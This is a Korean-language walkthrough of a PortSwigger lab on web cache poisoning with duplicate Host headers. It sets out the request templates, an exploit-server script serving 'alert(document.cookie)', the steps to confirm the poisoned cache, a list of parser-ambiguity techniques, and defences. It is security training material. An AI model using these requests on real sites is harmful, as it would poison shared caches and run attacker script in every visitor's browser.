# Lab: Web cache poisoning via ambiguous requests

## 개요

- **난이도**: Practitioner
- **주제**: HTTP Host header attacks — 모호한 요청(ambiguous request)을 이용한 웹 캐시 포이즈닝 / 중복 Host 헤더
- **링크**: https://portswigger.net/web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests

## 목표

Host 헤더를 반영해 캐시에 악성 응답을 저장(포이즈닝)시켜, 홈페이지를 방문하는
피해자의 브라우저에서 **공격자 서버의 스크립트(`alert(document.cookie)`)가 실행**되게 한다.

- 제공 도구: Exploit server (스크립트 호스팅), 피해자가 주기적으로 홈페이지 방문

## 배경 개념 — 모호한 요청과 캐시 포이즈닝

```
[웹 캐시 포이즈닝 복습]
  캐시는 "같은 키(cache key)" 를 가진 요청에 대해 저장된 응답을 재사용한다.
  보통 캐시 키는 경로+쿼리 정도만 포함하고, 일부 헤더(Host 등)는 키에서 제외된다.
  → 키에 포함되지 않지만 응답 내용에 영향을 주는 입력(unkeyed input)을
     조작하면, 저장되는 응답을 오염시켜 이후 모든 사용자에게 전달할 수 있다.

[이 랩의 포인트 — 모호한 요청]
  앱 서버(캐시 뒤)가 Host 헤더를 반영해 절대 URL(스크립트 src 등)을 만든다.
  하지만 Host 를 직접 바꾸면 캐시/프록시가 요청을 다른 곳으로 라우팅하거나 거부한다.
  → "하나의 요청에 Host 를 두 개" 넣어, 캐시와 백엔드가 서로 다른 Host 를
     해석하게 만든다(요청 모호성). 캐시는 첫 Host 로 라우팅/키 처리하고,
     백엔드는 두 번째 Host 를 응답 생성에 사용하는 식.

    GET / HTTP/1.1
    Host: <lab-host>
    Host: <exploit-server>
```

## 취약 지점

```
[근본 원인]
  1) 백엔드가 Host 헤더를 신뢰해 절대 URL(예: <script src>)을 생성한다.
  2) 캐시가 Host 를 캐시 키에서 제외(unkeyed)한다.
  3) 캐시와 백엔드가 "여러 개의 Host 헤더" 를 다르게 처리한다(모호성).
     → 정상 캐시 키로 저장되면서 응답에는 공격자 Host 가 반영된다.
```

## 공격 단계

### 0단계 — (주의) 랩 환경 이슈: 중복 Host 헤더 차단

```
[겪은 문제]
  중복 Host 헤더가 포함된 요청을 보냈을 때, 랩 앞단 방화벽/인프라에서
  "duplicate Host header" 로 요청이 차단되어 공격이 진행되지 않았다.

[대응]
  랩 인스턴스를 닫고 다시 열자(랩 재시작) 중복 Host 헤더가 허용되어
  정상적으로 공격을 이어갈 수 있었다.

[시사점]
  - 공격이 막힐 때, 그것이 "취약점이 없어서" 인지 "환경/인프라 측 제약" 때문인지
    구분해야 한다. 랩 재시작(인스턴스 리셋)으로 환경 변수를 초기화하는 것도
    유효한 트러블슈팅이다.
  - 실제 환경에서도 WAF/프록시의 요청 정규화 정책에 따라
    모호한 요청이 차단/정규화될 수 있음을 염두에 둔다.
```

### 1단계 — 캐시 동작과 Host 반영 확인

홈페이지 요청을 Burp Repeater 로 보내 응답을 관찰한다.

```http
GET / HTTP/1.1
Host: <lab-host>

```

```
[관찰]
  - 응답에 X-Cache: miss / hit, Age, Cache-Control 등 캐시 관련 헤더가 있다.
  - 응답 본문에 Host 를 반영한 절대 URL(예: 분석/트래킹 스크립트의
      <script src="//<lab-host>/resources/js/tracking.js"></script>)
    이 포함된다. → Host 가 응답에 반영되는 지점.
```

### 2단계 — 중복 Host 헤더로 응답에 공격자 도메인 주입

두 번째 Host 를 Exploit server 로 지정해 전송한다.

```http
GET / HTTP/1.1
Host: <lab-host>
Host: <exploit-server>

```

```
[결과]
  응답 본문의 스크립트 src 가 공격자 서버를 가리키도록 바뀐다.
    <script src="//<exploit-server>/resources/js/tracking.js"></script>
  → 캐시는 첫 Host 기준으로 처리하되, 백엔드는 두 번째 Host 를 반영.
```

### 3단계 — Exploit server 에 악성 스크립트 배치

Exploit server 의 파일 경로를 응답이 참조하는 경로와 맞춘다.

```
[Exploit server]
  File:    /resources/js/tracking.js
  Head:    Content-Type: application/javascript
  Body:    alert(document.cookie)
```

### 4단계 — 캐시 포이즈닝 확정

2단계 요청을 캐시에 저장시킨다(응답 헤더에서 `X-Cache: miss` → 재요청 시 `hit` 확인).

```
[확인]
  동일 요청 재전송 시 X-Cache: hit → 오염된 응답이 캐시에 저장됨.
  이제 홈페이지(/)를 방문하는 모든 사용자에게 공격자 스크립트가 전달된다.
```

### 5단계 — 피해자 실행 대기

```
[결과]
  피해자가 홈페이지를 방문하면 캐시된 오염 응답을 받고,
  브라우저에서 //<exploit-server>/resources/js/tracking.js 가 로드되어
  alert(document.cookie) 가 실행된다 → 랩 해결.

[정리]
  (환경) 중복 Host 차단 시 랩 재시작
    → Host 반영 지점(스크립트 src) 확인
    → 중복 Host 로 src 를 exploit-server 로 치환
    → exploit-server 에 tracking.js(alert) 배치
    → X-Cache: hit 로 캐시 저장 확정 → 피해자 방문 시 실행
```

## 테스트 방법론 (모호한 요청 기반 캐시 포이즈닝)

```
[1] 캐시 여부 판별
  - X-Cache, Age, Cache-Control, Vary 헤더 관찰.
  - 같은 요청 반복 시 miss→hit 전환, Age 증가 여부 확인.

[2] unkeyed 입력 탐색
  - Host, X-Forwarded-Host, X-Forwarded-Scheme 등을 바꿔
    응답이 변하면서도 캐시 키는 동일하게 유지되는 입력을 찾는다.

[3] 모호한 요청 기법
  - 중복 Host 헤더(Host: a / Host: b)
  - 절대 URL 요청라인 + Host 헤더 불일치
  - Host 에 포트/경로/공백 삽입
  → 캐시와 백엔드의 파싱 차이를 유발.

[4] 캐시 키 정밀 조정
  - 피해자가 실제로 요청하는 것과 동일한 캐시 키(경로/쿼리)로 저장되도록 맞춘다.
  - 다른 사용자에게 영향 없는 쿼리로 먼저 실험해 안전하게 검증한다.
```

## 방어

```
[근본 원칙]
  캐시에 영향을 주는 모든 입력을 캐시 키에 반영하거나, 애초에 반영하지 않는다.

[구체적 방어]
  1. Host 를 응답 생성에 쓰지 않기
     - 절대 URL 은 설정값 기반 도메인으로 생성(상대 URL 선호).

  2. 요청 정규화·거부
     - 중복 Host 헤더, 모호한 요청은 캐시/프록시 단에서 거부하거나 정규화.
     - 캐시와 백엔드의 헤더 파싱 규칙을 일치시킨다.

  3. 캐시 키 설계
     - 응답에 영향을 주는 헤더는 Vary 로 키에 포함.
     - 신뢰할 수 없는 입력이 반영된 응답은 캐시하지 않는다.

  4. Override 헤더 통제
     - X-Forwarded-Host 등은 신뢰된 프록시에서만 처리.
```

## 핵심 정리

- 백엔드가 Host 헤더로 스크립트 `src` 절대 URL 을 생성하고, 캐시는 Host 를 키에서 제외했다.
- **중복 Host 헤더**로 캐시(첫 Host 라우팅)와 백엔드(두 번째 Host 반영)의 파싱 차이를 유발해, 정상 캐시 키로 저장되는 응답에 공격자 도메인을 주입했다.
- `X-Cache: hit` 로 오염 응답이 캐시에 저장됨을 확정했고, 홈페이지 방문자 전원에게 공격자 스크립트가 전달되었다.
- **환경 이슈**: 중복 Host 헤더가 앞단 방화벽에서 차단될 수 있으며, 랩 인스턴스를 재시작하자 허용되어 진행되었다.

## 배운 점

- 공격이 막힐 때 "취약점 부재" 와 "환경/인프라 제약" 을 구분하는 습관이 중요하다. 이번엔 랩 재시작이라는 단순 조치가 해법이었다.
- 모호한 요청(중복 Host)은 캐시와 백엔드가 같은 요청을 서로 다르게 해석하게 만드는 전형적 기법이며, 이 "해석 차이" 자체가 공격 표면이다.
- 캐시 포이즈닝의 파급력은 1인 공격이 아니라 **캐시를 공유하는 모든 사용자**에게 미친다는 점에서 크다.
- `X-Cache`/`Age` 헤더로 저장 여부를 확인하는 습관이 캐시 공격의 성공/실패 판정에 필수다.
- 16장(Web Cache Poisoning)의 unkeyed header 개념이 Host 헤더 공격과 직접 연결된다.
